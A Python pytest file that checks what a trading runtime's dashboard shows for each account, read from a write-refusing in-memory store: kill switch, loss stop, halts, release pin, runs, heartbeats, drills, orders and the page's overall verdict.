"""`ithildin dashboard`: what its page shows of each account, and who may read it.

Each account is read from a store in memory whose writes raise, so a test fails
where the dashboard writes. Blobs of monitoring are written here with
monitoring's own types, because the tool reads them as JSON and cannot import
them.
"""

from __future__ import annotations

import dataclasses
import http.client
import io
import json
import os
import re
import shlex
import shutil
import subprocess
import threading
import zlib
from collections.abc import Iterator
from datetime import date, datetime, timedelta
from decimal import Decimal
from pathlib import Path

import pytest

from ithildinruntime.core import (
    BUNDLE_DRILL_RECORD_FORMAT,
    BUNDLE_PLAN_FORMAT,
    DRILLS,
    MONITORING_STAGE,
    PLAN_FORMAT,
    BlobHeader,
    BlobRef,
    BundleDrillRecord,
    BundlePlan,
    CapReached,
    DecisionResult,
    DrillRecord,
    HaltRecord,
    Heartbeat,
    Lease,
    LossReading,
    Mode,
    OutputFile,
    Plan,
    RunHalt,
    StopBlob,
    StrategyHalt,
    SupervisorStart,
    account,
    account_halts_prefix,
    account_lease_key,
    bundle_pin_key,
    caps_key,
    clock_key,
    drill_record_key,
    encode,
    encode_output,
    heartbeat_key,
    heartbeats_prefix,
    kill_switch_key,
    load_prefix,
    loss_stop_key,
    off_switch_key,
    order_id,
    output_key,
    pages_prefix,
    plan_key,
    release_pin_key,
    result_key,
    run_cap_key,
    run_halt_key,
    sha256_of,
    supervisor_start_key,
)
from ithildinruntime.journal import ClearEntry, Journal, StopFiredEntry, StopStoredEntry
from ithildinruntime.monitoring import watch
from ithildinruntime.monitoring.pages import PageClaim, PageSent
from ithildinruntime.monitoring.ping import PingRecord
from ithildinruntime.monitoring.stage import STATUS_OUTPUT, MonitoringStatus
from ithildinruntime.runtime import ithildin
from ithildinruntime.runtime.ithildin import dashboard, health, reads
from ithildinruntime.runtime.ithildin.clears import Tools
from ithildinruntime.runtime.ithildin.dashboard import Board
from ithildinruntime.runtime.ithildin.health import account_health, iso
from ithildinruntime.runtime.ithildin.release_check import Unreachable
from tests.support.journals import (
    BY,
    Memory,
    add,
    bring_in,
    close,
    confirm,
    decision,
    disputed,
    fill,
    planned,
    read,
    route,
    unmatched_fill,
)
from tests.test_ithildin_reads import (
    DECISION,
    DIGEST,
    HOLDS,
    NAME,
    NO_FIRING,
    NOW,
    RUN,
    SHADOW,
    STRATEGY_HALT,
    WRITER,
    Failing,
    NoGitHub,
    ReadOnly,
    a_firing_under,
    base,
    hold,
    no_blob_needed,
    no_caller,
    put,
    record,
    result,
    run_on,
)
from tests.test_ithildin_reads import run as command

PAPER = account("paper1")
HEADER = BlobHeader(
    1,
    "shadow",
    RUN,
    MONITORING_STAGE,
    STATUS_OUTPUT,
    DECISION,
    {},
    DIGEST,
    {"drill_rest": "c" * 64},
)


def stored_plan(run: str, bundle: str | None = None) -> bytes:
    """A run's plan with no decision, naming the bundle it ran or, with none, the image's."""
    plan = Plan(PLAN_FORMAT, "shadow", run, Mode.SHADOW, DIGEST, (), ())
    if bundle is None:
        return encode(plan)
    return encode(BundlePlan(**{**vars(plan), "format": BUNDLE_PLAN_FORMAT, "bundle": bundle}))


def shown(store: Memory, now: datetime = NOW, **kept: object) -> dict:
    """What the page shows of `SHADOW`, read from a copy of `store` that refuses writes."""
    frozen = ReadOnly(store.blobs)
    return account_health(frozen, SHADOW, now, **kept)  # type: ignore[arg-type]


def row(state: str, strategy: str = "drill_rest", runs: str | None = None) -> dict:
    """What the page's data holds of one strategy that something runs or holds."""
    return {"strategy": strategy, "state": state, "runs": runs, "named": True, "idle": False}


def monitored(
    store: Memory,
    status: MonitoringStatus,
    halt: HaltRecord | None = None,
    listed: bytes | None = None,
    decision: datetime = DECISION,
) -> None:
    """Monitoring's status of `decision`, and its result listing it, as monitoring stores both.

    `listed` names other bytes for the result to list, as a status left by an
    attempt whose result then listed another. A result with `halt` lists the
    status too, as a halted result lists what its stage captured.
    """
    header = dataclasses.replace(HEADER, decision_at=decision)
    key = output_key("shadow", RUN, decision, MONITORING_STAGE, STATUS_OUTPUT)
    data = encode_output(MonitoringStatus, OutputFile(header, (status,), False))
    put(store, key, data)
    made = DecisionResult(
        dataclasses.replace(header, kind="result"),
        (BlobRef(key, sha256_of(listed or data)),),
        halt,
    )
    put(store, result_key("shadow", RUN, decision, MONITORING_STAGE), encode(made))


def a_run(store: Memory) -> None:
    """A run with two stages of one decision, monitoring's status of it, a page and a drill."""
    put(store, plan_key("shadow", RUN), stored_plan(RUN))
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    put(store, result_key("shadow", RUN, DECISION, "risk"), result("risk", record("too large")))
    monitored(store, MonitoringStatus(DECISION, False, None, ("risk",)))
    claim = PageClaim(
        1, "mon-1", NOW, "a1", "c1", "risk halted", "Halts", "row 3", "first", "clears"
    )
    pages = pages_prefix("shadow", RUN)
    put(store, f"{pages}risk-halt/claim.json", encode(claim))
    put(store, f"{pages}risk-halt/sent.json", encode(PageSent(1, "mon-1", NOW)))
    put(
        store, f"{pages}store-out/claim.json", encode(dataclasses.replace(claim, reason="no store"))
    )


def drill(at: datetime, deployment: str = "shadow", held: bool = True) -> DrillRecord:
    return DrillRecord(
        1, "stored-halt", "r", "paper", "shadow", deployment, RUN, DIGEST, at, held, True, None,
        "owner", "a note",
    )  # fmt: skip


# What the page shows of one account


def test_a_quiet_account_shows_every_panel_with_nothing_read_failed() -> None:
    store, _ = base()
    got = shown(store)
    assert (got["code"], got["unread"]) == (0, [])
    assert got["switch"] == {"state": "not pulled"}
    assert got["strategies"] == [row("on")]
    assert got["stop"] == {"state": "not fired", "known": True}
    assert got["halts"] == {"open": [], "missed": [], "counted_clears": True}
    assert got["pin"] == {"state": "stored", "digest": DIGEST}
    assert got["run"] is None
    assert got["load"] == {"known": True, "items": []}
    assert got["silent"] is None
    assert got["needs"] == []
    assert got["verdict"] == {"state": "warn", "words": "No run in the last 7 days"}
    assert got["read_at"] == "2026-12-01T20:00:00Z"
    json.dumps(got)


def test_the_newest_run_shows_each_stage_and_monitorings_status_of_each_decision() -> None:
    store, _ = base()
    a_run(store)
    run = shown(store)["run"]
    assert (run["name"], run["ended"], run["plan"], run["caps"]) == (RUN, "open", True, [])
    assert run["stages"] == ["data", "monitoring", "risk"]
    (one,) = run["decisions"]
    assert one["at"] == "2026-12-01T19:40:00Z"
    assert one["cells"]["data"] == {"state": "ok"}
    assert one["cells"]["risk"] == {
        "state": "halt",
        "reason": "too large",
        "command": f"ithildin halt explain --account {NAME} shadow/{RUN}/20261201T194000Z/risk",
    }
    assert one["status"] == {"state": "halt", "halted": ["risk"]}


def test_the_page_names_a_workers_heartbeat_as_kept_on_the_host() -> None:
    # A worker touches its heartbeat file on the host, so the page lists it among what it cannot
    # read rather than among what nothing writes.
    store, _ = base()
    got = shown(store)
    assert "heartbeat" not in got["not_stored"]
    assert (
        got["not_stored"]
        == "the last sort's outcome, any pair leg left open, and the next gate's rows"
    )
    assert "a worker's heartbeat file, which the host keeps" in got["outside"]
    assert not any("request budget" in o for o in got["outside"])


def test_a_read_of_the_brokers_clock_is_no_stage_result() -> None:
    # The send stage stores a read of the broker's clock before each order, under the stage's
    # folder, so a decision part way through its orders holds one before its send result.
    store, _ = base()
    a_run(store)
    order = order_id("chan", DECISION, 1)
    put(store, clock_key("shadow", RUN, DECISION, "execution/send", order, 1), b"{}")
    run = shown(store)["run"]
    assert run["stages"] == ["data", "monitoring", "risk"]
    (one,) = run["decisions"]
    assert "execution/send" not in one["cells"]


def test_the_pages_show_each_claim_and_whether_its_sent_record_is_stored() -> None:
    store, _ = base()
    a_run(store)
    pages = shown(store)["pages"]
    assert pages["known"] is True
    assert [(p["page"], p["reason"], p["sent"]) for p in pages["items"]] == [
        ("risk-halt", "risk halted", True),
        ("store-out", "no store", False),
    ]
    assert pages["items"][0]["claimed_at"] == "2026-12-01T20:00:00Z"


def test_the_newest_run_of_the_last_week_shows_with_its_own_date() -> None:
    store, _ = base()
    a_run(store)
    older = "2026-11-30"
    put(
        store,
        result_key("shadow", older, DECISION - timedelta(days=1), "data"),
        result("data", None),
    )
    assert shown(store)["run"]["name"] == RUN
    # An evening after 00:00 UTC still shows the session that just ended, by its own date, and
    # so does a weekend after it.
    assert shown(store, NOW + timedelta(hours=5))["run"]["name"] == RUN
    assert shown(store, NOW + timedelta(days=4))["run"]["name"] == RUN
    assert shown(store, NOW + timedelta(days=9))["run"] is None


def test_the_page_and_status_name_the_strategies_that_run_and_that_will() -> None:
    store, _ = base()
    a_run(store)
    ours, theirs = "b" * 64, "c" * 64
    put(store, plan_key("shadow", RUN), stored_plan(RUN, ours))
    put(store, bundle_pin_key(), json.dumps({"strategies": theirs}).encode())
    at = NOW - timedelta(days=1)
    named = vars(drill(at)) | {"format": BUNDLE_DRILL_RECORD_FORMAT, "bundle": ours}
    put(store, drill_record_key("stored-halt", at), encode(BundleDrillRecord(**named)))
    got = shown(store)
    assert got["strategies_pin"] == {"state": "stored", "said": f"bundle {theirs[:12]}"}
    assert got["run"]["strategies"] == f"bundle {ours[:12]}"
    assert got["drills"]["items"][0]["strategies"] == f"bundle {ours[:12]}"
    lines = "\n".join(command(store, "status")[1])
    assert f"strategies' pin: bundle {theirs[:12]}, which the next session takes" in lines
    assert f"Its plan names bundle {ours[:12]}" in lines


@pytest.mark.parametrize("held", [None, b"{", b'{"strategies": "a-planted-name"}'])
def test_a_strategies_pin_that_names_nothing_needs_a_look(held: bytes | None) -> None:
    store, _ = base()
    del store.blobs[bundle_pin_key()]
    if held is not None:
        put(store, bundle_pin_key(), held)
    got = shown(store)
    (need,) = [n for n in got["needs"] if "strategies' pin names no choice" in n["what"]]
    assert need["sev"] == "warn" and "the next session starts nothing" in need["what"]
    status = command(store, "status")
    assert "strategies' pin" in "\n".join(map(str, status))
    assert "a-planted-name" not in json.dumps(got) + "\n".join(map(str, status))


def test_a_weekday_market_holiday_shows_its_own_run_with_no_decision() -> None:
    store, _ = base()
    a_run(store)
    # The holiday's run stores a plan of ping-only entries and no decision's result.
    holiday = (date.fromisoformat(RUN) + timedelta(days=1)).isoformat()
    put(store, plan_key("shadow", holiday), stored_plan(holiday))
    beat = NOW + timedelta(days=1, seconds=-30)
    put(
        store,
        heartbeat_key("shadow", "supervisor", beat),
        encode(Heartbeat(1, "sup-1", beat, None)),
    )
    got = shown(store, NOW + timedelta(days=1))
    assert got["run"]["name"] == holiday
    assert got["run"]["decisions"] == []
    assert got["run"]["plan"] is True
    # The holiday's run is open, and the page does not say it trades.
    assert got["verdict"] == {"state": "ok", "words": "Run open, no decision stored"}


def test_a_halted_run_or_an_open_halt_reads_as_halted() -> None:
    store, _ = base()
    a_run(store)
    put(store, run_halt_key("shadow", RUN), encode(RunHalt(1, "shadow", RUN, "a fault", NOW)))
    got = shown(store)
    assert got["verdict"] == {"state": "halt", "words": "Run halted: a fault"}
    assert got["needs"][0] == {
        "sev": "halt",
        "what": f"Run {RUN} halted: a fault",
        "command": f"ithildin halt explain --account {NAME}",
        "at": None,
    }
    quiet, _ = base()
    hold(quiet)
    got = shown(quiet)
    assert got["verdict"] == {"state": "halt", "words": "Halted"}
    assert got["halts"]["open"][0]["command"].startswith(f"ithildin halt explain --account {NAME}")


def test_the_kill_switch_reads_first_among_what_stops_trading() -> None:
    store, _ = base()
    hold(store)
    put(store, kill_switch_key(NAME), b"")
    got = shown(store)
    assert got["switch"]["state"] == "pulled"
    assert got["verdict"] == {"state": "halt", "words": "Kill switch pulled"}


def test_a_read_that_fails_shows_its_line_and_hides_nothing_else() -> None:
    store, _ = base()
    a_run(store)
    put(store, result_key("shadow", RUN, DECISION, "data"), b"not json")
    got = shown(store)
    assert got["run"]["decisions"][0]["cells"]["data"] == {"state": "unread"}
    assert got["run"]["decisions"][0]["cells"]["risk"]["state"] == "halt"
    assert len(got["unread"]) == 1
    assert "data" in got["unread"][0]
    assert got["code"] != ithildin.DONE
    assert got["needs"][-1] == {
        "sev": "warn",
        "what": got["unread"][0],
        "command": None,
        "at": None,
    }
    assert got["pages"]["items"]
    quiet, _ = base()
    put(quiet, drill_record_key("stored-halt", NOW), b"not json")
    assert shown(quiet)["verdict"] == {"state": "warn", "words": "Some reads failed"}


def test_the_orders_are_the_newest_runs_from_the_journal() -> None:
    store, journal = base()
    a_run(store)
    later = DECISION + timedelta(minutes=20)
    one, other = planned(1, 4, at=DECISION), planned(1, 3, at=later)
    ours = dataclasses.replace(decision(one, at=DECISION), deployment="shadow")
    for made in (read(), ours, *route("Acknowledged", one)):
        add(journal, made)
    # Paper's decision of the same day names another deployment.
    theirs = add(journal, decision(other, at=later))
    for made in route("Intended", other, decided=theirs):
        add(journal, made)
    got = shown(store)["orders"]
    assert got["known"] is True
    assert [(o["client_order_id"], o["state"], o["qty"]) for o in got["items"]] == [
        (one.client_order_id, "Acknowledged", "4")
    ]


def test_a_closes_orders_are_among_the_newest_runs() -> None:
    store, journal = base()
    a_run(store)
    add(journal, read())
    started_by = bring_in(journal, fill("x::1", "x-1", 4), account=NAME)
    add(journal, read(DECISION))
    leg = planned(1, -4, at=DECISION)
    ours = close(leg, fill=started_by, at=DECISION, deployment="shadow", run=RUN)
    seq = add(journal, ours)
    for made in route("Acknowledged", leg, decided=seq, closing=True):
        add(journal, made)
    (got,) = shown(store)["orders"]["items"]
    assert (got["client_order_id"], got["state"], got["qty"]) == (
        leg.client_order_id,
        "Acknowledged",
        "-4",
    )


def test_each_drill_shows_its_newest_record_of_this_deployment() -> None:
    store, _ = base()
    for days, deployment, held in ((2, "shadow", False), (1, "shadow", True), (0, "other", False)):
        at = NOW - timedelta(days=days)
        put(store, drill_record_key("stored-halt", at), encode(drill(at, deployment, held)))
    (got,) = shown(store)["drills"]["items"]
    assert (got["drill"], got["at"], got["held"], got["digest"], got["push"]) == (
        "stored-halt",
        "2026-11-30T20:00:00Z",
        True,
        DIGEST,
        True,
    )
    # The row is the one the tool records for the drill now, not the record's own.
    assert got["row"] == DRILLS["stored-halt"].row != "r"


def test_drill_records_that_cannot_be_listed_read_as_not_known() -> None:
    store, _ = base()
    failing = Failing(store.blobs, "503 SlowDown", lists={"drills/"})
    got = account_health(failing, SHADOW, NOW)
    assert got["drills"] == {"known": False, "items": []}
    assert got["unread"]


def test_the_drill_figure_is_out_of_the_drills_with_a_record_of_this_deployment() -> None:
    store, _ = base()
    at = NOW - timedelta(days=1)
    put(store, drill_record_key("stored-halt", at), encode(drill(at)))
    # A drill run only by another deployment is not listed or counted here.
    put(store, drill_record_key("kill-switch", at), encode(drill(at, "other")))
    # A drill of this deployment that failed is listed and counted, but not held.
    failed = dataclasses.replace(drill(at, held=False), drill="dead-man")
    put(store, drill_record_key("dead-man", at), encode(failed))
    # One that held on another release is listed and counted, but not held on the pin.
    off_pin = dataclasses.replace(drill(at), drill="push-topic", digest="sha256:" + "b" * 64)
    put(store, drill_record_key("push-topic", at), encode(off_pin))
    got = shown(store)
    items = [d["drill"] for d in got["drills"]["items"]]
    assert items == ["dead-man", "push-topic", "stored-halt"]
    assert set(got["drills"]) == {"known", "items"}
    assert (got["tiles"]["drills_held"], got["tiles"]["drills_total"]) == (1, 3)


def test_the_heartbeats_show_the_supervisors_and_the_newest_ping() -> None:
    store, _ = base()
    beat = NOW - timedelta(minutes=2)
    put(
        store,
        heartbeat_key("shadow", "supervisor", beat),
        encode(Heartbeat(1, "sup-1", beat, None)),
    )
    ping = NOW - timedelta(minutes=1)
    put(store, heartbeat_key("shadow", "monitoring", ping), encode(PingRecord(1, "m", ping, True)))
    beats = shown(store)["beats"]
    assert beats == {
        "supervisor": {"at": "2026-12-01T19:58:00Z"},
        "ping": {
            "at": "2026-12-01T19:59:00Z",
            "as_stored": "2026-12-01T19:59:00.000000Z",
            "withheld": True,
        },
    }


def test_a_kept_journal_reads_each_entry_once_across_refreshes() -> None:
    store, journal = base()
    for _ in range(5):
        add(journal, read())
    frozen = ReadOnly(store.blobs)
    kept = Journal(frozen, NAME)
    results: dict = {}
    account_health(frozen, SHADOW, NOW, kept, results)
    before = frozen.gets
    account_health(frozen, SHADOW, NOW, kept, results)
    entries = [k for k in store.blobs if k.startswith(f"journal/{NAME}/")]
    assert frozen.gets - before < len(entries)


def test_kept_results_are_not_read_again() -> None:
    store, _ = base()
    a_run(store)
    frozen = ReadOnly(store.blobs)
    results: dict = {}
    account_health(frozen, SHADOW, NOW, None, results)
    assert len(results) == 3
    before = frozen.gets
    account_health(frozen, SHADOW, NOW, None, results)
    kept = frozen.gets - before
    before = frozen.gets
    account_health(frozen, SHADOW, NOW, None, {})
    assert frozen.gets - before == kept + 3


def test_monitorings_names_and_bound_are_the_ones_monitoring_uses() -> None:
    # The tool may not import monitoring, so these copies are held to monitoring's own.
    assert health._STATUS == STATUS_OUTPUT
    assert health.SUPERVISOR_LIMIT == watch.SUPERVISOR_LIMIT


def test_monitorings_status_shows_where_its_result_lists_it_with_the_same_hash() -> None:
    store, _ = base()
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    monitored(store, MonitoringStatus(DECISION, True, DECISION, ()))
    got = shown(store)
    assert got["run"]["decisions"][0]["status"] == {"state": "ok", "halted": []}
    assert got["verdict"] == {"state": "warn", "words": got["silent"]}
    # A status left by an attempt whose result then halted is not the decision's.
    monitored(store, MonitoringStatus(DECISION, True, DECISION, ()), record("S3 did not answer"))
    got = shown(store)
    assert got["run"]["decisions"][0]["status"] == {"state": "none"}
    assert got["run"]["decisions"][0]["cells"]["monitoring"]["state"] == "halt"
    # Bytes the result does not list are read as failed, never as the decision's status.
    monitored(store, MonitoringStatus(DECISION, True, DECISION, ()), listed=b"other")
    got = shown(store)
    assert got["run"]["decisions"][0]["status"] == {"state": "unread"}
    assert any("monitoring status" in line and "SHA-256" in line for line in got["unread"])


def a_fired_stop(store: Memory, journal: Journal) -> int:
    reading = LossReading(Decimal("101"), Decimal("100"), True, NOW.date())
    entry = StopFiredEntry("a" * 32, None, None, None, reading, "the day's loss read past it")
    seq = add(journal, entry)
    data = encode(StopBlob(entry.firing, NAME, None, None, None, reading, entry.reason, seq))
    tag = store.create(loss_stop_key(NAME), data, sha256_of(data))
    add(journal, StopStoredEntry(seq, tag))
    return seq


def test_a_fired_stop_reads_as_halted_and_copies_status_never_its_clear() -> None:
    # A stop's clear has rules the page cannot see, such as waiting for a stall's restart, so
    # the page copies `status`, which names the clear beside what it waits on.
    store, journal = base()
    seq = a_fired_stop(store, journal)
    got = shown(store)
    status = f"ithildin status --account {NAME}"
    assert got["stop"]["command"] == status
    assert got["verdict"] == {"state": "halt", "words": "Loss stop fired"}
    assert got["needs"][0]["command"] == status
    assert f"entry {seq}" in got["needs"][0]["what"]
    for need in got["needs"]:
        assert "stop clear" not in (need["command"] or "")
    assert got["tiles"]["stop"] == "halt"


@pytest.mark.parametrize("held", NO_FIRING)
def test_the_page_names_the_firing_where_the_stops_blob_holds_none(held: str) -> None:
    store, seq = a_firing_under(held)
    got = shown(store)
    assert got["stop"]["state"] == "fired" and got["tiles"]["stop"] == "halt"
    assert f"entry {seq} fired it" in got["needs"][0]["what"]
    assert f". {HOLDS[held]}, which stops a close after a broker's trade too" in got["stop"]["why"]
    assert got["needs"][0]["command"] == f"ithildin status --account {NAME}"
    # The page says it too where the journal cannot be read to name the firing.
    failing = Failing(store.blobs, "503 SlowDown", lists={f"journal/{NAME}/"})
    why = account_health(failing, SHADOW, NOW)["stop"]["why"]
    assert why == (
        "the journal could not be read, so the firing in force is not known. "
        f"{HOLDS[held]}, which stops a close after a broker's trade too"
    )


def test_a_fired_stop_with_its_journal_unread_names_no_entry_to_clear() -> None:
    store, journal = base()
    a_fired_stop(store, journal)
    failing = Failing(store.blobs, "503 SlowDown", lists={f"journal/{NAME}/"})
    got = account_health(failing, SHADOW, NOW)
    assert got["stop"]["state"] == "fired"
    assert got["stop"]["command"] == f"ithildin status --account {NAME}"


@pytest.mark.parametrize(
    ("failed", "words"),
    [
        (kill_switch_key, "Kill switch not read, so execution reads it as pulled"),
        (loss_stop_key, "Loss stop not read, so execution sends no order"),
    ],
)
def test_a_switch_or_stop_not_read_reads_as_execution_reads_it(failed, words: str) -> None:
    store, _ = base()
    key = failed(NAME)
    failing = Failing(store.blobs, "503 SlowDown", gets={key}, heads={key})
    got = account_health(failing, SHADOW, NOW)
    assert got["verdict"] == {"state": "halt", "words": words}
    assert got["needs"][0] == {
        "sev": "halt",
        "what": words,
        "command": f"ithildin status --account {NAME}",
        "at": None,
    }


def test_a_strategys_off_switch_reads_as_off_or_not_read() -> None:
    store, _ = base()
    put(store, off_switch_key(NAME, "drill_rest"), b"")
    got = shown(store)
    assert got["strategies"] == [row("off")]
    assert got["verdict"] == {"state": "warn", "words": "A strategy is switched off"}
    quiet, _ = base()
    key = off_switch_key(NAME, "drill_rest")
    got = account_health(Failing(quiet.blobs, "503 SlowDown", gets={key}), SHADOW, NOW)
    assert got["strategies"] == [row("unread")]
    assert got["verdict"] == {
        "state": "warn",
        "words": "A strategy's off switch was not read, so it halts",
    }


def test_a_pulled_switch_copies_status_and_never_a_clear() -> None:
    store, _ = base()
    put(store, kill_switch_key(NAME), b"")
    got = shown(store)
    assert got["needs"]
    for need in got["needs"]:
        assert "switch clear" not in (need["command"] or "")
    assert got["needs"][0]["command"] == f"ithildin status --account {NAME}"


def test_the_newest_decision_halted_reads_as_needing_a_look() -> None:
    store, _ = base()
    a_run(store)
    got = shown(store)
    assert got["verdict"] == {"state": "warn", "words": "The newest decision halted at risk"}
    assert got["needs"][0] == {
        "sev": "warn",
        "what": "The newest decision halted at risk: too large",
        "command": f"ithildin halt explain --account {NAME} shadow/{RUN}/20261201T194000Z/risk",
        "at": "2026-12-01T19:40:00Z",
    }


def test_an_open_run_with_no_live_supervisor_needs_a_look() -> None:
    store, _ = base()
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    got = shown(store)
    words = "No supervisor heartbeat is stored in the last 24 hours, in an open run"
    assert got["verdict"] == {"state": "warn", "words": words}
    beat = NOW - timedelta(seconds=61)
    put(
        store,
        heartbeat_key("shadow", "supervisor", beat),
        encode(Heartbeat(1, "sup-1", beat, None)),
    )
    words = "The supervisor's newest heartbeat is of 2026-12-01T19:58:59Z, in an open run"
    assert shown(store)["verdict"] == {"state": "warn", "words": words}
    beat = NOW - timedelta(seconds=30)
    put(
        store,
        heartbeat_key("shadow", "supervisor", beat),
        encode(Heartbeat(1, "sup-1", beat, None)),
    )
    assert shown(store)["verdict"] == {"state": "ok", "words": "Trading"}
    ping = NOW - timedelta(seconds=10)
    put(store, heartbeat_key("shadow", "monitoring", ping), encode(PingRecord(1, "m", ping, True)))
    words = "Monitoring withheld its newest dead-man ping"
    assert shown(store)["verdict"] == {"state": "warn", "words": words}


def test_the_heartbeat_and_ping_lines_read_exactly_the_last_24_hours() -> None:
    store, _ = base()
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    old = NOW - timedelta(days=1, seconds=1)
    put(store, heartbeat_key("shadow", "supervisor", old), encode(Heartbeat(1, "sup-1", old, None)))
    put(store, heartbeat_key("shadow", "monitoring", old), encode(PingRecord(1, "m", old, False)))
    got = shown(store)
    assert got["beats"] == {"supervisor": None, "ping": None}
    words = "No supervisor heartbeat is stored in the last 24 hours, in an open run"
    assert got["verdict"] == {"state": "warn", "words": words}
    new = NOW - timedelta(days=1) + timedelta(seconds=1)
    put(store, heartbeat_key("shadow", "supervisor", new), encode(Heartbeat(1, "sup-1", new, None)))
    put(store, heartbeat_key("shadow", "monitoring", new), encode(PingRecord(1, "m", new, False)))
    got = shown(store)
    assert got["beats"]["supervisor"]["at"] == iso(new)
    assert got["beats"]["ping"]["at"] == iso(new)


def test_a_pin_that_names_no_digest_needs_a_look_since_every_clear_refuses() -> None:
    store, _ = base()
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    beat = NOW - timedelta(seconds=30)
    put(
        store,
        heartbeat_key("shadow", "supervisor", beat),
        encode(Heartbeat(1, "sup-1", beat, None)),
    )
    assert shown(store)["verdict"] == {"state": "ok", "words": "Trading"}
    pinned = store.blobs[release_pin_key()]
    cases = (
        (
            b'{"digest": "latest"}',
            "The pin names no release digest, so every clear and the next session's start "
            "refuse. Only a hand write leaves a pin so, so tell the owner",
        ),
        (
            None,
            "No release is pinned, so every clear and the next session's start refuse. "
            "Tell the owner",
        ),
    )
    for pin, words in cases:
        if pin is None:
            del store.blobs[release_pin_key()]
        else:
            put(store, release_pin_key(), pin)
        got = shown(store)
        assert got["verdict"] == {"state": "warn", "words": words}
        assert {"sev": "warn", "what": words, "command": None, "at": None} in got["needs"]
    # A pin that could not be read is a failed read, never a claim that none is stored.
    put(store, release_pin_key(), pinned)
    got = account_health(
        Failing(store.blobs, "503 SlowDown", gets={release_pin_key()}), SHADOW, NOW
    )
    assert got["verdict"] == {"state": "warn", "words": "Some reads failed"}
    assert not [n for n in got["needs"] if "pinned" in n["what"] or "pin names" in n["what"]]


def test_a_run_that_stopped_cleanly_reads_as_ended() -> None:
    store, _ = base()
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    put(store, f"runs/shadow/{RUN}/stop.json", b"{}")
    got = shown(store)
    assert got["run"]["ended"] == "stopped cleanly"
    assert got["verdict"] == {"state": "ok", "words": "Session ended"}


def test_a_run_halt_names_each_restart_cap_it_reached() -> None:
    store, _ = base()
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    put(store, run_halt_key("shadow", RUN), encode(RunHalt(1, "shadow", RUN, "a cap", NOW)))
    cap = CapReached(1, "shadow", RUN, "alpha", 4, 3, 0, 2, "it ended with status 1", NOW)
    put(store, run_cap_key("shadow", RUN, "alpha"), encode(cap))
    got = shown(store)
    assert got["run"]["caps"] == [
        {
            "component": "alpha",
            "count": 4,
            "cap": 3,
            "running": 0,
            "instances": 2,
            "last_exit": "it ended with status 1",
            "at": "2026-12-01T20:00:00Z",
        }
    ]
    assert [n["command"] for n in got["needs"]] == [f"ithildin halt explain --account {NAME}"] * 2


@pytest.mark.parametrize(
    ("worse", "better"),
    [
        ("switch", "switch unread"),
        ("switch unread", "stop"),
        ("stop", "stop unread"),
        ("stop unread", "halt"),
        ("halt", "run halt"),
        ("run halt", "decision"),
        ("decision", "silent"),
        ("silent", "unpinned"),
        ("unpinned", "strategy"),
        ("strategy", "strategy unread"),
        ("strategy unread", "unread"),
        ("unread", "no run"),
    ],
)
def test_the_verdict_names_the_worst_of_two(worse: str, better: str) -> None:
    def verdict_of(*cases: str) -> dict:
        quiet = shown(base()[0])
        state = {
            **quiet,
            "run": {
                "name": RUN,
                "ended": "open",
                "decisions": [],
                "caps": [],
            },
            "silent": None,
        }
        # The worse case is set last, so where two set one field, as a switch pulled and one
        # not read do, the state holds the worse.
        for case in reversed(cases):
            if case == "switch":
                state["switch"] = {"state": "pulled", "stored_at": "x", "entries": []}
            elif case == "switch unread":
                state["switch"] = {"state": "unread"}
            elif case == "stop unread":
                state["stop"] = {"state": "unread"}
            elif case == "strategy unread":
                unread = row("unread", "other")
                state["strategies"] = [*state["strategies"], unread]
            elif case == "no run":
                state["run"] = None
            elif case == "stop":
                state["stop"] = {"state": "fired", "why": "w", "command": "c"}
            elif case == "halt":
                state["halts"] = {"open": [{"id": "h"}], "missed": [], "counted_clears": True}
            elif case == "run halt":
                state["run"] = {**state["run"], "ended": "halted: a fault"}
            elif case == "decision":
                cell = {"state": "halt", "reason": "r", "command": "c"}
                newest = {"at": "x", "cells": {"risk": cell}, "status": {"state": "none"}}
                newest["worst"] = health._worst(["risk"], newest)
                state["run"] = {**state["run"], "decisions": [newest]}
            elif case == "silent":
                state["silent"] = "silent"
            elif case == "unpinned":
                state["pin"] = {"state": "none"}
            elif case == "strategy":
                state["strategies"] = [row("off")]
            elif case == "unread":
                state["unread"] = ["a line"]
        return health._verdict(state)

    assert verdict_of(worse, better) == verdict_of(worse)
    assert verdict_of(worse) != verdict_of(better)


def test_an_order_whose_cancel_was_sent_still_waits_on_the_broker() -> None:
    store, journal = base()
    a_run(store)
    one = planned(1, 4, at=DECISION)
    ours = dataclasses.replace(decision(one, at=DECISION), deployment="shadow")
    for made in (read(), ours, *route("CancelSent", one)):
        add(journal, made)
    got = shown(store)
    (order,) = got["orders"]["items"]
    assert (order["state"], order["working"]) == ("CancelSent", True)
    assert any(n["what"].startswith(f"Order {one.client_order_id}") for n in got["needs"])


def test_an_order_of_an_older_run_is_not_the_newest_runs() -> None:
    store, journal = base()
    a_run(store)
    older = DECISION - timedelta(days=1)
    one = planned(1, 4, at=older)
    theirs = dataclasses.replace(decision(one, at=older), deployment="shadow", run="2026-11-30")
    for made in (read(), theirs, *route("Acknowledged", one)):
        add(journal, made)
    assert shown(store)["orders"] == {"known": True, "items": []}


def test_the_halts_name_their_kind() -> None:
    store, _ = base()
    hold(store)
    (halt,) = shown(store)["halts"]["open"]
    assert halt["kind"] == "account halt"
    stopped = StrategyHalt(1, NAME, "drill_rest", "unclean_stop", "unclean", RUN, NOW)
    strategy, firing = STRATEGY_HALT.split("/")
    put(store, f"accounts/{NAME}/strategies/{strategy}/halts/{firing}.json", encode(stopped))
    halts = {h["id"]: h for h in shown(store)["halts"]["open"]}
    # A firing's own id, so the page offers the command that reads it, as for an account halt.
    assert halts[STRATEGY_HALT]["kind"] == "strategy halt"
    assert halts[STRATEGY_HALT]["command"] == (
        f"ithildin halt explain --account {NAME} {STRATEGY_HALT}"
    )
    assert sorted(h["kind"] for h in halts.values()) == ["account halt", "strategy halt"]


def test_an_outside_fill_the_owners_blob_does_not_confirm_is_an_open_halt() -> None:
    store, journal = base()
    add(journal, read())
    seq = bring_in(journal, fill("x::1", "x-1", 1), account=NAME, stored=False)
    (halt,) = shown(store)["halts"]["open"]
    assert (halt["id"], halt["kind"]) == (str(seq), "outside fill")
